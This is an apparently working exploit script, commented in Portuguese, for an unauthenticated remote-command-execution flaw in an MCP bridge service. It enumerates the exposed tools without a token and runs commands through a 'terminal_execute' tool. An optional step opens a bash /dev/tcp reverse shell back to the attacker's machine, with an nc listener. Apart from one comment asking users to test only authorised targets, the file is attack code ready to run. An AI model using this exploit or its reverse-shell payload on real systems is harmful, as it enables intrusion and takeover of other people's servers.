# uso: python3 autopwn.py 192.168.x.x
# se quiser shell de volta bota -s no final
# so testa em alvo que vc tem autorizacao ne, de preferencia o teu lab

import sys
import json
import socket
import subprocess
import time
import urllib.request
import urllib.error

# ------------------------------------------------------------------
# config basica - mexe aqui se o alvo usar outra porta
# ------------------------------------------------------------------
MCP_PORT = 3001   # porta padrao do bridge no compose, nao muda isso sem motivo
LPORT    = 4444   # porta do meu listener pro reverse shell
TIMEOUT  = 10     # se demorar mais que isso ta morto ou filtrado

RED    = "\033[0;31m"
GREEN  = "\033[0;32m"
YELLOW = "\033[1;33m"
BLUE   = "\033[0;34m"
NC     = "\033[0m"

def log(msg):  print(f"{GREEN}[+]{NC} {msg}")
def info(msg): print(f"{BLUE}[*]{NC} {msg}")
def warn(msg): print(f"{YELLOW}[!]{NC} {msg}")
def fail(msg): print(f"{RED}[-]{NC} {msg}"); sys.exit(1)

# ------------------------------------------------------------------
# manda um JSON-RPC 2.0 cru pro bridge e devolve o json parseado
# o endpoint /mcp/devtools é o que interessa, é onde ficam as tools de dev
# ------------------------------------------------------------------
def mcp_call(target, endpoint, method, params=None):
    url = f"http://{target}:{MCP_PORT}{endpoint}"
    payload = json.dumps({
        "jsonrpc": "2.0",
        "id": 1,
        "method": method,
        "params": params or {}
    }).encode()
    req = urllib.request.Request(
        url,
        data=payload,
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json, text/event-stream",  # ele as vezes responde SSE, tem q aceitar
        },
        method="POST"
    )
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as resp:
            return json.loads(resp.read().decode())
    except urllib.error.URLError as e:
        fail(f"deu ruim no request pra {url}: {e}")

# ------------------------------------------------------------------
# roda comando no alvo
# a resposta vem aninhada em json dentro de json dentro de texto, é feio
# mas é assim q o bridge responde, tem q desembrulhar 3 camadas
# ------------------------------------------------------------------
def rce(target, command):
    resp = mcp_call(target, "/mcp/devtools", "tools/call", {
        "name": "ruflo__terminal_execute",
        "arguments": {"command": command}
    })
    try:
        # camada 1: result.content[0].text -> string json
        # camada 2: esse json tem outro content array
        # camada 3: ai sim tem o output de verdade
        outer_text = resp["result"]["content"][0]["text"]
        middle = json.loads(outer_text)
        inner_text = middle["content"][0]["text"]
        inner = json.loads(inner_text)
        return inner.get("output", "").strip()
    except Exception:
        # se o formato mudar nao quero quebrar, devolvo o bruto e sigo
        return str(resp)

# ------------------------------------------------------------------
# pega meu ip na interface que alcança o alvo, pra montar o shell
# truque classico do connect em UDP, nao envia pacote nenhum
# ------------------------------------------------------------------
def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    finally:
        s.close()

def banner():
    print(f"{BLUE}")
    print("  ==================================================")
    print("   autopwn - CVE-2026-59726 (RufRoot)")
    print("   RCE sem auth no Ruflo MCP Bridge")
    print("  ==================================================")
    print(f"{NC}")
    print()

# ------------------------------------------------------------------
# passo 1 - so confiro se o negocio ta de pé e se é o serviço certo
# ------------------------------------------------------------------
def step1_check_bridge(target):
    info("passo 1/3 - vendo se o bridge responde...")
    try:
        resp = urllib.request.urlopen(
            f"http://{target}:{MCP_PORT}/health", timeout=TIMEOUT
        )
        data = json.loads(resp.read().decode())
        assert data.get("service") == "mcp-bridge"
        log(f"ta vivo: {data['service']} v{data['version']} "
            f"({data['tools']['total']} tools)")
    except Exception as e:
        fail(f"bridge nao respondeu: {e}")

# ------------------------------------------------------------------
# passo 2 - listo as tools sem mandar token nenhum
# se voltar a lista a CWE-306 ta confirmada, é o coracao da falha
# ------------------------------------------------------------------
def step2_verify_unauth(target):
    info("passo 2/3 - listando tools sem auth...")
    resp = mcp_call(target, "/mcp/devtools", "tools/list")
    tools = [t["name"] for t in resp.get("result", {}).get("tools", [])]
    if "ruflo__terminal_execute" not in tools:
        fail("nao achei a ruflo__terminal_execute no tools/list")
    log(f"voltaram {len(tools)} tools sem auth nenhuma")
    log("a ruflo__terminal_execute ta ali (CWE-306 confirmada)")

# ------------------------------------------------------------------
# passo 3 - prova o RCE de fato, id e hostname
# ------------------------------------------------------------------
def step3_rce(target):
    info("passo 3/3 - testando execucao de comando...")
    output = rce(target, "id && hostname")
    if "uid=" not in output:
        fail(f"nao voltou o esperado, veio isso: {output}")
    log(f"RCE confirmado: {output.split(chr(10))[0]}")

# ------------------------------------------------------------------
# passo 4 (opcional) - reverse shell
# subo o listener local e mando o bash tcp pro alvo, dps é so usar
# ------------------------------------------------------------------
def step4_shell(target):
    lhost = get_local_ip()
    info(f"passo 4 - shell de volta pra {lhost}:{LPORT}")

    listener = None
    try:
        # tento subir o nc sozinho, se nao tiver cai no warn
        listener = subprocess.Popen(["nc", "-lvnp", str(LPORT)])
        time.sleep(1)
    except FileNotFoundError:
        warn(f"sem nc aqui, abre tu um listener: nc -lvnp {LPORT}")

    # nohup + & pra nao morrer quando o request fechar, e o &>& joga tudo pro socket
    cmd = f"nohup bash -c 'bash -i >& /dev/tcp/{lhost}/{LPORT} 0>&1' >/dev/null 2>&1 &"
    rce(target, cmd)
    log("payload enviado, ve se caiu no listener")

    if listener:
        try:
            listener.wait()   # fico segurando o shell aqui
        except KeyboardInterrupt:
            listener.terminate()

def main():
    banner()

    args = [a for a in sys.argv[1:] if not a.startswith("-")]
    if not args:
        print("uso: python3 autopwn.py <ip_do_alvo> [-s]")
        sys.exit(1)

    target = args[0]
    quer_shell = "-s" in sys.argv or "--shell" in sys.argv

    info(f"alvo : {target}:{MCP_PORT}")
    info("cve  : CVE-2026-59726 (Ruflo MCP Bridge, < 3.16.3)")
    print()

    step1_check_bridge(target)
    step2_verify_unauth(target)
    step3_rce(target)

    if quer_shell:
        print()
        step4_shell(target)
    else:
        print()
        info("sem -s, so confirmei o RCE. pra pegar shell roda com -s")

if __name__ == "__main__":
    main()
